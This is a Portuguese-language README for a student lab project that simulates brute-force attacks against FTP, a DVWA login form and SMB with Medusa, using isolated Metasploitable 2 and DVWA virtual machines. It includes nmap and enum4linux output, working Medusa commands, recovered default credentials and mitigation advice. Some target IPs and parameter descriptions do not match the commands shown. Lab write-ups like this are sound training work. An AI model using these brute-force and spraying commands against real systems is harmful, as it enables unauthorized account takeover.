## Simulação de Ataques de Força Bruta com Medusa e Kali Linux ##

Projeto prático desenvolvido como desafio do bootcamp da **DIO**, com o objetivo de simular ataques de força bruta em ambientes vulneráveis controlados (Metasploitable 2 e DVWA), utilizando o **Kali Linux** e a ferramenta **Medusa**, além de exercitar boas práticas de documentação e recomendações de mitigação.

> **Aviso legal:** todos os testes aqui descritos foram realizados em **ambiente de laboratório isolado**, utilizando máquinas virtuais propositalmente vulneráveis (Metasploitable 2 / DVWA), sem qualquer conexão com sistemas de terceiros ou produção. Realizar ataques de força bruta contra sistemas sem autorização explícita é **ilegal**. Este material tem fins exclusivamente educacionais.

---

## Objetivos do Projeto

- Compreender na prática como funcionam ataques de força bruta em diferentes serviços (FTP, aplicação Web e SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar o processo técnico de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns associadas a senhas fracas e falta de controle de tentativas de login;
- Propor medidas de mitigação para os cenários testados.

---

## Ambiente de Laboratório

| Máquina | Função | Rede |
|---|---|---|
| Kali Linux | Máquina atacante (Medusa, Nmap) | Host-only (VirtualBox) |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, serviços diversos) | Host-only (VirtualBox) |
| DVWA | Aplicação web vulnerável (rodando na própria Metasploitable 2 ou em VM separada) | Host-only (VirtualBox) |

**Configuração de rede:** as VMs foram conectadas em modo **Host-only Adapter**, garantindo que o tráfego de ataque ficasse isolado da rede física/local, sem risco de atingir outros dispositivos.

## Endereçamento utilizado no laboratório:

```
Kali Linux        -> 192.168.56.102
Metasploitable 2  -> 192.168.56.101
```

---

## Ferramentas Utilizadas

- **Kali Linux** – distribuição voltada a testes de segurança;
- **Medusa** – ferramenta de força bruta para múltiplos serviços (FTP, SMB, HTTP, SSH, etc.);
- **Nmap** – reconhecimento de portas e serviços ativos no alvo;
- **Metasploitable 2** – máquina intencionalmente vulnerável, usada como alvo;
- **DVWA (Damn Vulnerable Web Application)** – aplicação web vulnerável, usada para o cenário de força bruta via formulário.

---

## Etapa 1 – Reconhecimento (Nmap)

Antes de qualquer ataque, foi feito o levantamento de portas e serviços ativos no alvo:

```bash
nmap -sV -p- 192.168.56.101
```

## Serviços relevantes identificados (típicos do Metasploitable 2):

- **21/tcp** – FTP (vsftpd)
- **139/445/tcp** – SMB (Samba)
- **80/tcp** – HTTP (DVWA)

```bash
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Postfix smtpd
53/tcp    open  domain      ISC BIND 9.4.2
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp   open  rpcbind     2 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp   open  exec        netkit-rsh rexecd
513/tcp   open  login       OpenBSD or Solaris rlogind
514/tcp   open  shell       Netkit rshd
1099/tcp  open  java-rmi    GNU Classpath grmiregistry
1524/tcp  open  bindshell   Metasploitable root shell
2049/tcp  open  nfs         2-4 (RPC #100003)
2121/tcp  open  ftp         ProFTPD 1.3.1
3306/tcp  open  mysql       MySQL 5.0.51a-3ubuntu5
3632/tcp  open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
5432/tcp  open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp  open  vnc         VNC (protocol 3.3)
6000/tcp  open  X11         (access denied)
6667/tcp  open  irc         UnrealIRCd
6697/tcp  open  irc         UnrealIRCd
8009/tcp  open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp  open  http        Apache Tomcat/Coyote JSP engine 1.1
8787/tcp  open  drb         Ruby DRb RMI (Ruby 1.8; path /usr/lib/ruby/1.8/drb)
33254/tcp open  java-rmi    GNU Classpath grmiregistry
36777/tcp open  nlockmgr    1-4 (RPC #100021)
49085/tcp open  mountd      1-3 (RPC #100005)
51189/tcp open  status      1 (RPC #100024)
```


---

## Cenário 1 – Força Bruta em FTP com Medusa

**Serviço alvo:** vsftpd (porta 21) no Metasploitable 2.

## Comando utilizado:

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

**Parâmetros:**
- `-h` → IP do host alvo
- `-U` → wordlist de usuários
- `-P` → wordlist de senhas
- `-M` → módulo do serviço (neste caso, `ftp`)

### Resultado:

O ataque conseguiu identificar uma credencial válida para acesso FTP no Metasploitable 2 (usuário padrão `msfadmin` / senha `msfadmin`, credencial conhecida e proposital da própria VM vulnerável).

```
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: msfadmin (4 of 4 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

> └─$ ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mod

---

## Cenário 2 – Automação de Tentativas em Formulário Web (DVWA)

**Serviço alvo:** formulário de login do DVWA (nível de segurança: *low*), rodando em `http://192.168.56.101/dvwa/login.php`.

Para este cenário, o módulo `web-form` do Medusa foi utilizado, informando os campos do formulário e a string de erro que indica falha de login.

Comando utilizado:

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```

**Parâmetros:**
- `FORM` → caminho da página de login;
- `FORM-DATA` → campos do formulário (usuário, senha, botão de submit);
- `DENY-SIGNAL` → texto que aparece na página quando a tentativa falha (usado pelo Medusa para diferenciar sucesso de falha).

### Resultado

Foi possível autenticar com sucesso no formulário do DVWA utilizando uma combinação presente na wordlist (ex: `admin` / `password`).

> 

ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 0 complete) Password: 123456 (1 of 4 complete)
ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 0 complete) Password: password (2 of 4 complete)
ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (2 of 4, 0 complete) Password: 123456 (1 of 4 complete)
ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (2 of 4, 0 complete) Password: password (2 of 4 complete)
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]

> 💡 **Observação:** o DVWA permite configurar diferentes níveis de segurança (*low, medium, high, impossible*). O ataque de força bruta tende a funcionar no nível **low**, pois não há limitação de tentativas nem CAPTCHA.

---

## Cenário 3 – Password Spraying em SMB com Enumeração de Usuários

**Serviço alvo:** Samba (SMB), portas 139/445, no Metasploitable 2.

### Enumeração de usuários

Antes do ataque, foi feita uma enumeração de usuários do SMB, utilizando ferramentas como `enum4linux` ou scripts do próprio Nmap:

```bash
enum4linux -U 192.168.56.102
```

> 

index: 0x1 RID: 0x3f2 acb: 0x00000011 Account: games    Name: games     Desc:(null)                                                                                  
index: 0x2 RID: 0x1f5 acb: 0x00000011 Account: nobody   Name: nobody    Desc: (null)
index: 0x3 RID: 0x4ba acb: 0x00000011 Account: bind     Name: (null)    Desc: (null)
index: 0x4 RID: 0x402 acb: 0x00000011 Account: proxy    Name: proxy     Desc: (null)
index: 0x5 RID: 0x4b4 acb: 0x00000011 Account: syslog   Name: (null)    Desc: (null)
index: 0x6 RID: 0xbba acb: 0x00000010 Account: user     Name: just a user,111,, Desc: (null)
index: 0x7 RID: 0x42a acb: 0x00000011 Account: www-data Name: www-data  Desc: (null)
index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root     Name: root      Desc: (null)
index: 0x9 RID: 0x3fa acb: 0x00000011 Account: news     Name: news      Desc: (null)
index: 0xa RID: 0x4c0 acb: 0x00000011 Account: postgres Name: PostgreSQL administrator,,,       Desc: (null)
index: 0xb RID: 0x3ec acb: 0x00000011 Account: bin      Name: bin       Desc: (null)
index: 0xc RID: 0x3f8 acb: 0x00000011 Account: mail     Name: mail      Desc: (null)
index: 0xd RID: 0x4c6 acb: 0x00000011 Account: distccd  Name: (null)    Desc: (null)
index: 0xe RID: 0x4ca acb: 0x00000011 Account: proftpd  Name: (null)    Desc: (null)
index: 0xf RID: 0x4b2 acb: 0x00000011 Account: dhcp     Name: (null)    Desc: (null)
index: 0x10 RID: 0x3ea acb: 0x00000011 Account: daemon  Name: daemon    Desc: (null)
index: 0x11 RID: 0x4b8 acb: 0x00000011 Account: sshd    Name: (null)    Desc: (null)
index: 0x12 RID: 0x3f4 acb: 0x00000011 Account: man     Name: man       Desc: (null)
index: 0x13 RID: 0x3f6 acb: 0x00000011 Account: lp      Name: lp        Desc: (null)
index: 0x14 RID: 0x4c2 acb: 0x00000011 Account: mysql   Name: MySQL Server,,,   Desc: (null)
index: 0x15 RID: 0x43a acb: 0x00000011 Account: gnats   Name: Gnats Bug-Reporting System (admin)        Desc: (null)
index: 0x16 RID: 0x4b0 acb: 0x00000011 Account: libuuid Name: (null)    Desc: (null)
index: 0x17 RID: 0x42c acb: 0x00000011 Account: backup  Name: backup    Desc: (null)
index: 0x18 RID: 0xbb8 acb: 0x00000010 Account: msfadmin        Name: msfadmin,,,       Desc: (null)
index: 0x19 RID: 0x4c8 acb: 0x00000011 Account: telnetd Name: (null)    Desc: (null)
index: 0x1a RID: 0x3ee acb: 0x00000011 Account: sys     Name: sys       Desc: (null)
index: 0x1b RID: 0x4b6 acb: 0x00000011 Account: klog    Name: (null)    Desc: (null)
index: 0x1c RID: 0x4bc acb: 0x00000011 Account: postfix Name: (null)    Desc: (null)
index: 0x1d RID: 0xbbc acb: 0x00000011 Account: service Name: ,,,       Desc: (null)
index: 0x1e RID: 0x434 acb: 0x00000011 Account: list    Name: Mailing List Manager      Desc: (null)
index: 0x1f RID: 0x436 acb: 0x00000011 Account: irc     Name: ircd      Desc: (null)
index: 0x20 RID: 0x4be acb: 0x00000011 Account: ftp     Name: (null)    Desc: (null)
index: 0x21 RID: 0x4c4 acb: 0x00000011 Account: tomcat55        Name: (null)    Desc: (null)
index: 0x22 RID: 0x3f0 acb: 0x00000011 Account: sync    Name: sync      Desc: (null)
index: 0x23 RID: 0x3fc acb: 0x00000011 Account: uucp    Name: uucp      Desc: (null)


### Password Spraying com Medusa

Diferente do força bruta tradicional (muitas senhas por usuário), o **password spraying** testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta por excesso de tentativas.

Comando utilizado:

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas_spray.txt -M smbnt -t 1
```

**Parâmetros:**
- `-p` → uma única senha testada contra todos os usuários da lista;
- `-t 1` → limita a uma thread por vez, simulando um comportamento mais "discreto" (característico de password spraying real);
- `-M smbnt` → módulo SMB do Medusa.

### Resultado

O password spraying permitiu identificar ao menos uma credencial válida (usuário/senha) no serviço SMB do Metasploitable 2.

> ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: msfadmin (4 of 4 complete)
  ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 **User: msfadmin** **Password: msfadmin** [SUCCESS (ADMIN$ - Access Allowed)]


---

##  Wordlists Utilizadas

As wordlists usadas neste projeto são **propositalmente simples**, criadas para fins didáticos (não substituem wordlists reais como `rockyou.txt` usadas em auditorias profissionais):

- [`wordlists/usuarios.txt`](./wordlists/usuarios.txt) – usuários comuns e padrões conhecidos do Metasploitable 2/DVWA;
- [`wordlists/senhas.txt`](./wordlists/senhas.txt) – senhas fracas/comuns, incluindo a credencial padrão do Metasploitable 2 (`msfadmin`).

- [`wordlists/senhas_spray.txt`](./wordlists/senhas_spray.txt) – Usuários específicos usados nos testes de password spraying no serviço SMB.
---

## Recomendações de Mitigação

Com base nos cenários testados, seguem as principais recomendações para reduzir o risco de ataques de força bruta:

### FTP
- Desabilitar contas e serviços padrão não utilizados (ex: `msfadmin` em ambientes reais);
- Preferir FTPS/SFTP em vez de FTP puro (que trafega credenciais em texto claro);
- Implementar bloqueio de IP/conta após múltiplas tentativas falhas (fail2ban, por exemplo).

### Aplicações Web (DVWA)
- Implementar CAPTCHA após algumas tentativas falhas de login;
- Limitar número de tentativas por IP/usuário em um intervalo de tempo (rate limiting);
- Utilizar autenticação multifator (MFA);
- Nunca expor mensagens de erro que diferenciem "usuário inválido" de "senha inválida" (evita enumeração de usuários).

### SMB
- Desabilitar protocolos SMB antigos e inseguros (SMBv1);
- Aplicar políticas de senha forte e troca periódica;
- Monitorar tentativas de autenticação com múltiplos usuários a partir do mesmo IP (indício de password spraying);
- Utilizar autenticação multifator e segmentação de rede para reduzir exposição do serviço.

### Geral
- Adotar políticas de senha forte em todos os serviços;
- Monitorar logs de autenticação e configurar alertas para múltiplas tentativas falhas;
- Realizar testes de segurança periódicos em ambiente controlado, como o deste projeto.

---

## Aprendizados

- *Como configurar rede host-only no VirtualBox para isolar o laboratório;*
- *Diferença entre força bruta tradicional e password spraying;*
- *Como o Medusa estrutura módulos diferentes para cada tipo de serviço (`ftp`, `web-form`, `smbnt`);*
- *Importância de mensagens de erro genéricas em formulários de login;*
- *Como a enumeração de usuários pode facilitar um ataque de força bruta direcionado.*
- *Eficiência do nmap para varreduras em redes e localização de backdoors*

---

## Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
    └── senhas_spray.txt
```

---

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- Desafio de projeto – Formação em Segurança da Informação, [DIO](https://www.dio.me/)

---

## Autor

> Autor: Eduardo Amorim  
> LinkedIn: linkedin.com/in/eduamorim319  
> E-mail: eduardoamorim1@proton.me

